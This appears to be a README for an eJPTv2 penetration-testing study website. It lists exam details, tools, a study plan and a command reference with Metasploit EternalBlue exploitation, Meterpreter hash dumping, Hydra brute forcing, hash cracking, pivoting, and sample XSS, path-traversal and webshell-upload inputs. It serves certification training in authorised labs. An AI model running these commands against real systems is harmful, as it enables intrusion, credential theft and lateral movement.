eJPTv2 Complete Study Guide

> A comprehensive, self-contained HTML study reference for the **eLearnSecurity Junior Penetration Tester v2 (eJPTv2)** certification — covering every exam domain from networking fundamentals to post-exploitation and pivoting.

---

## Table of Contents

- [Overview](#overview)
- [About the eJPTv2 Exam](#about-the-ejptv2-exam)
- [What's Inside](#whats-inside)
- [Getting Started](#getting-started)
- [Website Sections](#website-sections)
  - [1. Penetration Testing Methodology](#1-penetration-testing-methodology)
  - [2. Networking Fundamentals](#2-networking-fundamentals)
  - [3. Core Tools](#3-core-tools)
  - [4. Command Reference](#4-command-reference)
  - [5. Web Application Testing](#5-web-application-testing)
  - [6. Study Resources](#6-study-resources)
  - [7. Study Roadmap & Exam Strategy](#7-study-roadmap--exam-strategy)
- [Knowledge Domains](#knowledge-domains)
- [Tools Covered](#tools-covered)
- [Exam Tips](#exam-tips)
- [Certification Progression Path](#certification-progression-path)
- [Prerequisites](#prerequisites)
- [Recommended Study Schedule](#recommended-study-schedule)
- [External Resources](#external-resources)
- [File Structure](#file-structure)
- [Technical Details](#technical-details)
- [Disclaimer](#disclaimer)

---

## Overview

This project is a **single-file HTML study website** designed to serve as a complete reference guide for anyone preparing for the eJPTv2 certification exam. It covers all four knowledge domains tested on the exam:

- Assessment Methodologies
- Host & Network Auditing
- Host & Network Penetration Testing
- Web Application Penetration Testing

The guide is presented in a clean, dark terminal-style interface with interactive command tabs, a structured study roadmap, and quick-reference tables — everything you need in one place, usable offline.

---

## About the eJPTv2 Exam

| Detail | Info |
|---|---|
| **Full Name** | eLearnSecurity Junior Penetration Tester v2 |
| **Issued By** | INE / eLearnSecurity |
| **Level** | Entry-level / Junior |
| **Format** | 35 questions (multiple choice + hands-on lab) |
| **Lab Access** | 48 hours |
| **Pass Mark** | 70% (≥ 25/35 correct) |
| **Exam Environment** | Live Kali Linux instance provided |
| **Validity** | Lifetime (no expiry) |
| **Voucher Cost** | ~$200 USD (via ine.com) |
| **Avg Study Time** | 4–8 weeks (1–2 hrs/day) |

The eJPTv2 is widely regarded as the **best entry-level hands-on penetration testing certification** available. Unlike theory-only exams, it places you in a real lab environment where you must attack machines and answer questions based on what you find — making practical skills essential.

---

## What's Inside

```
ejptv2-guide.html
│
├── Hero Section
│   ├── Exam statistics (questions, pass mark, lab time)
│   └── Quick navigation links
│
├── Methodology Section
│   ├── 5-phase pentest lifecycle diagram
│   └── 4 knowledge domain cards (detailed bullet points)
│
├── Networking Section
│   └── 12 essential ports reference table
│
├── Tools Section
│   └── 9 core tool cards with descriptions
│
├── Command Reference Section (interactive tabs)
│   ├── Nmap commands
│   ├── Metasploit / Meterpreter commands
│   ├── Hydra / Hashcat / John commands
│   ├── Pivoting & post-exploitation commands
│   └── Linux essential commands
│
├── Web Application Section
│   └── OWASP Top 10 vulnerability table
│
├── Resources Section
│   └── 6 free and paid study platforms
│
└── Roadmap Section
    ├── 7-step weekly study plan
    ├── 4 exam day strategy tips
    └── Certification progression path
```

---

## Getting Started

### Option 1 — Open directly in browser

```bash
# Simply open the HTML file in any modern browser
open ejptv2-guide.html          # macOS
xdg-open ejptv2-guide.html      # Linux
start ejptv2-guide.html         # Windows
```

### Option 2 — Serve locally

```bash
# Python 3
python3 -m http.server 8080
# Then visit http://localhost:8080/ejptv2-guide.html

# Node.js (npx)
npx serve .
```

### Option 3 — Host on GitHub Pages

1. Create a repository on GitHub
2. Place `ejptv2-guide.html` as `index.html` in the root
3. Enable GitHub Pages under Settings → Pages
4. Access at `https://yourusername.github.io/repo-name`

> **Note:** The website requires an internet connection on first load to fetch Google Fonts (JetBrains Mono and Syne). All other functionality works fully offline.

---

## Website Sections

### 1. Penetration Testing Methodology

Covers the 5-phase penetration testing lifecycle used in the eJPTv2:

| Phase | Description |
|---|---|
| **Reconnaissance** | OSINT, passive info gathering, target scoping |
| **Scanning** | Nmap port scanning, service enumeration |
| **Exploitation** | Gaining initial access via vulnerabilities |
| **Post-Exploitation** | Pivoting, persistence, privilege escalation |
| **Reporting** | Documenting findings and remediation steps |

Also includes four detailed knowledge domain cards covering:
- Networking Fundamentals
- Assessment Methodologies
- Host & Network Auditing
- Exploitation Skills

---

### 2. Networking Fundamentals

A quick-reference table of the **12 most important ports** for the exam:

| Port | Protocol | Description |
|---|---|---|
| 21 | FTP | File Transfer Protocol |
| 22 | SSH | Secure Shell — encrypted remote access |
| 23 | Telnet | Unencrypted remote access |
| 25 | SMTP | Email sending |
| 53 | DNS | Domain Name System (TCP + UDP) |
| 80 | HTTP | Unencrypted web traffic |
| 110 | POP3 | Email retrieval |
| 139/445 | SMB | Windows file sharing |
| 443 | HTTPS | Encrypted web (TLS) |
| 3306 | MySQL | MySQL database |
| 3389 | RDP | Windows Remote Desktop |
| 8080 | HTTP-Alt | Alternate web / proxy port |

**OSI Model knowledge required:**

- Layer 1 — Physical
- Layer 2 — Data Link (MAC, ARP)
- Layer 3 — Network (IP, ICMP)
- Layer 4 — Transport (TCP, UDP)
- Layer 5/6/7 — Session / Presentation / Application (HTTP, DNS, FTP)

---

### 3. Core Tools

Nine tools you must be comfortable with before sitting the exam:

| Tool | Category | Primary Use |
|---|---|---|
| **Nmap** | Network Scanner | Port scanning, OS/service detection, NSE scripts |
| **Metasploit** | Exploitation Framework | Module-based exploitation, Meterpreter sessions |
| **Burp Suite** | Web Proxy | HTTP interception, SQLi/XSS testing, Intruder |
| **Wireshark** | Packet Analyser | Traffic capture, credential sniffing |
| **Hydra** | Brute Forcer | Online attacks against SSH, FTP, HTTP forms |
| **Gobuster** | Directory Enumerator | Web directory and subdomain brute-forcing |
| **John the Ripper** | Hash Cracker | Offline CPU-based hash cracking |
| **Hashcat** | GPU Hash Cracker | Faster GPU-accelerated hash cracking |
| **Netcat** | Network Utility | Reverse shells, listeners, file transfers |

---

### 4. Command Reference

The website includes an **interactive tabbed command reference** covering five categories. Key commands are listed below:

#### Nmap

```bash
# Host discovery
nmap -sn 192.168.1.0/24

# SYN stealth scan
nmap -sS -p 1-1000 <target>

# Full port scan
nmap -p- <target>

# Service + version detection
nmap -sV <target>

# OS fingerprinting
nmap -O <target>

# Aggressive scan (OS + version + scripts + traceroute)
nmap -A <target>

# NSE script — EternalBlue SMB check
nmap --script smb-vuln-ms17-010 <target>

# Save output in all formats
nmap -oA output_file <target>
```

#### Metasploit / Meterpreter

```bash
# Launch
msfconsole

# Search and use modules
search eternalblue
use exploit/windows/smb/ms17_010_eternalblue
show options

# Configure and run
set RHOSTS 192.168.1.10
set LHOST 192.168.1.5
set payload windows/x64/meterpreter/reverse_tcp
run

# Meterpreter post-exploitation
sysinfo          # system info
getuid           # current user
getsystem        # attempt privilege escalation
hashdump         # dump NTLM hashes
shell            # drop to OS shell
upload / download
background       # background the session
sessions -l      # list sessions
sessions -i 1    # interact with session
```

#### Hydra — Brute Forcing

```bash
# SSH
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10

# FTP
hydra -l admin -P rockyou.txt ftp://192.168.1.10

# HTTP POST form
hydra -l admin -P rockyou.txt 192.168.1.10 http-post-form \
  "/login:user=^USER^&pass=^PASS^:Invalid credentials"

# John the Ripper — crack hashes
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt

# Hashcat — NTLM (mode 1000)
hashcat -m 1000 hashes.txt rockyou.txt
```

#### Pivoting & Post-Exploitation

```bash
# Add route through compromised host (Meterpreter)
run autoroute -s 10.10.10.0/24

# Port forwarding
portfwd add -l 8080 -p 80 -r 10.10.10.5

# SOCKS proxy setup (in Metasploit)
use auxiliary/server/socks_proxy
set SRVPORT 9050
set VERSION 5
run

# Scan internal network via proxychains
proxychains nmap -sT 10.10.10.0/24

# Directory enumeration
gobuster dir -u http://target -w /usr/share/wordlists/dirb/common.txt

# SQLmap
sqlmap -u "http://target/page?id=1" --dbs
```

#### Linux Essentials

```bash
# Network info
ip a
netstat -tulpn

# User info
whoami && id
sudo -l
cat /etc/passwd
cat /etc/shadow       # root only

# File searching
find / -name "*.txt" 2>/dev/null
grep -r "password" /var/www/
find / -perm -u=s -type f 2>/dev/null   # SUID binaries (privesc)

# Process management
ps aux
kill -9 <PID>
```

---

### 5. Web Application Testing

Covers the key OWASP Top 10 vulnerabilities tested in the web application domain:

| Vulnerability | Severity | Detection Method |
|---|---|---|
| SQL Injection | Critical | `'` test, sqlmap |
| Cross-Site Scripting | High | `<script>alert(1)</script>` in input fields |
| Directory Traversal | High | `../../../etc/passwd` in file parameters |
| Broken Authentication | Critical | Default creds, Hydra brute force |
| Sensitive Data Exposure | High | robots.txt, .git, .bak files via Gobuster |
| Security Misconfiguration | Medium | Nikto, admin page enumeration |
| File Upload Vulnerability | Critical | Upload .php webshell, bypass via Burp |

---

### 6. Study Resources

| Resource | Cost | Best For |
|---|---|---|
| INE Starter Pass | Free tier | Official PTS learning path |
| TryHackMe — Pre-Security | Free | Linux + networking basics |
| TryHackMe — Jr Penetration Tester | Free/Paid | Full eJPT-aligned path |
| HackTheBox Starting Point | Free | Beginner lab machines |
| TCM — Practical Ethical Hacking | ~$30 | Deep Metasploit + AD + pivoting |
| YouTube — John Hammond | Free | CTF walkthroughs and tool tutorials |

---

### 7. Study Roadmap & Exam Strategy

A structured 7-step weekly plan with estimated timeframes, followed by four exam day strategy tips and the certification progression path (eJPTv2 → eWPT → eCPPT → OSCP).

---

## Knowledge Domains

The eJPTv2 exam is built around four official knowledge domains:

### Domain 1 — Assessment Methodologies (25%)
- Penetration testing types (black/grey/white box)
- Rules of engagement and written authorisation
- PTES and OWASP testing frameworks
- CVE, CVSS scoring and severity classification
- Report writing — executive summary and technical findings

### Domain 2 — Host & Network Auditing (25%)
- Network discovery and host identification
- Service enumeration (FTP, SSH, SMB, RDP, HTTP)
- Banner grabbing and version fingerprinting
- DNS zone transfers and subdomain enumeration
- Vulnerability scanning using Nmap NSE and Metasploit auxiliaries

### Domain 3 — Host & Network Penetration Testing (35%)
- Exploitation using Metasploit Framework
- Meterpreter post-exploitation commands
- Password attacks — brute force and hash cracking
- Privilege escalation techniques (SUID, sudo misconfig)
- Pivoting through networks — routing, port forwarding, SOCKS proxy

### Domain 4 — Web Application Penetration Testing (15%)
- HTTP protocol understanding
- OWASP Top 10 identification
- Directory and file enumeration
- SQLi and XSS detection and exploitation basics
- File upload vulnerabilities

---

## Tools Covered

### Scanning & Enumeration
- **Nmap** — network mapping and port scanning
- **Netcat (nc)** — connection testing, banner grabbing, shells

### Exploitation
- **Metasploit Framework (msfconsole)** — full exploitation framework
- **SQLmap** — automated SQL injection testing

### Web Application
- **Burp Suite Community** — HTTP proxy and web app testing
- **Gobuster** — web directory and subdomain enumeration
- **Nikto** — web server vulnerability scanner

### Password Attacks
- **Hydra** — online brute-force attacks
- **John the Ripper** — offline CPU hash cracking
- **Hashcat** — offline GPU hash cracking

### Traffic Analysis
- **Wireshark** — packet capture and analysis
- **tcpdump** — command-line packet capture

### Post-Exploitation
- **Meterpreter** — advanced post-exploitation shell (via Metasploit)
- **Proxychains** — route traffic through SOCKS proxies

---

## Exam Tips

1. **Read all 35 questions before touching anything.** Many answers come from enumeration alone — no exploitation required. This saves hours.

2. **Start with a full network sweep.** Run `nmap -sn` on the entire /24 subnet provided before doing anything else. Map the environment first.

3. **Take detailed notes throughout.** Log every IP address, open port, service version, credential found, and flag collected. Use CherryTree, Obsidian, or a plain text file.

4. **Don't tunnel-vision on one machine.** If something isn't working after 20 minutes, move to another target and come back with fresh eyes. You have 48 hours.

5. **Check for default credentials early.** Many exam machines use default or weak credentials (admin/admin, root/root, admin/password). Always try these before running a brute force.

6. **Enumerate everything, not just obvious services.** Check all open ports — something unusual running on a non-standard port is often the intended attack path.

7. **Use Metasploit's auxiliary modules for enumeration.** `auxiliary/scanner/smb/smb_version`, `auxiliary/scanner/ftp/ftp_login`, etc. are just as important as exploit modules.

---

## Certification Progression Path

```
eJPTv2  ──►  eWPT  ──►  eCPPT  ──►  OSCP
  │             │           │           │
Junior       Web App    Advanced    Industry
Pentester    Specialist  Pentester   Standard
```

| Cert | Issuer | Focus | After eJPTv2? |
|---|---|---|---|
| **eWPT** | INE/eLS | Web Application Pentesting | Recommended next |
| **eCPPT** | INE/eLS | Network + Advanced Exploitation | After eWPT |
| **OSCP** | Offensive Security | Real-world pentesting | Industry gold standard |
| **CEH** | EC-Council | Theory-based ethical hacking | Alternative path |
| **CompTIA PenTest+** | CompTIA | Vendor-neutral pentest | Alternative path |

---

## Prerequisites

While the eJPTv2 is beginner-friendly, the following will help significantly:

- **Basic Linux comfort** — navigating the terminal, editing files, running commands
- **Basic networking knowledge** — understanding what IP addresses and ports are
- **Curiosity and patience** — the most important trait in penetration testing

No programming experience is required for eJPTv2.

---

## Recommended Study Schedule

### Condensed (4 weeks — intensive)

| Week | Focus | Hours/Day |
|---|---|---|
| 1 | Linux + Networking (TryHackMe Pre-Security) | 3–4 hrs |
| 2 | Nmap + Metasploit basics (INE PTS) | 3–4 hrs |
| 3 | Web app + Hydra + John (TryHackMe Jr Pentester) | 3–4 hrs |
| 4 | Post-exploitation + pivoting + HackTheBox practice | 3–4 hrs |

### Standard (6–8 weeks — recommended)

| Week | Focus | Hours/Day |
|---|---|---|
| 1 | Linux fundamentals | 1–2 hrs |
| 2 | Networking + TCP/IP | 1–2 hrs |
| 3 | Nmap mastery | 1–2 hrs |
| 4 | Metasploit + exploitation | 2 hrs |
| 5 | Web app testing + Burp Suite | 1–2 hrs |
| 6 | Post-exploitation + pivoting | 2 hrs |
| 7 | Practice labs (TryHackMe + HackTheBox) | 2–3 hrs |
| 8 | Review + exam booking | — |

---

## External Resources

### Official
- [INE eJPTv2 Exam Page](https://ine.com/certifications/ejpt-certification)
- [INE Penetration Testing Student (PTS) Course](https://my.ine.com/CyberSecurity/learning-paths/61f88d91-79ff-4d8f-af68-873883ca7ff8/penetration-testing-student)

### Practice Platforms
- [TryHackMe](https://tryhackme.com) — Pre-Security and Jr Penetration Tester paths
- [HackTheBox](https://hackthebox.com) — Starting Point machines
- [VulnHub](https://vulnhub.com) — Downloadable vulnerable VMs

### Tools Documentation
- [Nmap Reference Guide](https://nmap.org/book/man.html)
- [Metasploit Unleashed](https://www.offensive-security.com/metasploit-unleashed/)
- [Burp Suite Documentation](https://portswigger.net/burp/documentation)
- [OWASP Testing Guide](https://owasp.org/www-project-web-security-testing-guide/)

### Wordlists
- [SecLists (GitHub)](https://github.com/danielmiessler/SecLists) — comprehensive wordlist collection
- `/usr/share/wordlists/rockyou.txt` — pre-installed on Kali Linux

---

## File Structure

```
ejptv2-study-guide/
│
├── README.md              ← this file
└── ejptv2-guide.html      ← complete study website (single file)
```

The entire website is contained within a **single HTML file** — no dependencies, no build steps, no frameworks. Open it directly in any browser.

---

## Technical Details

| Detail | Info |
|---|---|
| **File type** | Single-file HTML |
| **Dependencies** | Google Fonts (JetBrains Mono, Syne) — loaded via CDN |
| **Offline capable** | Yes (except fonts on first load) |
| **JavaScript** | Minimal — tab switching only |
| **CSS framework** | None — custom CSS variables |
| **Responsive** | Yes — mobile-friendly layout |
| **Dark mode** | Always on (terminal aesthetic) |
| **Browser support** | All modern browsers (Chrome, Firefox, Safari, Edge) |

---

## Disclaimer

This study guide is intended **strictly for educational purposes** and for preparing for the eJPTv2 certification exam in legal, authorised lab environments.

- Always obtain **written permission** before performing any penetration testing activity
- Never use these techniques against systems you do not own or have explicit authorisation to test
- Unauthorised access to computer systems is **illegal** in most jurisdictions worldwide
- The eJPTv2 exam environment is a controlled, isolated lab — all techniques are practised safely within it

The tools, techniques, and commands documented here are industry-standard skills taught in accredited cybersecurity programmes worldwide.

---

*Good luck with your eJPTv2 exam. Enumerate everything, take notes, and read the questions first.* 🎯
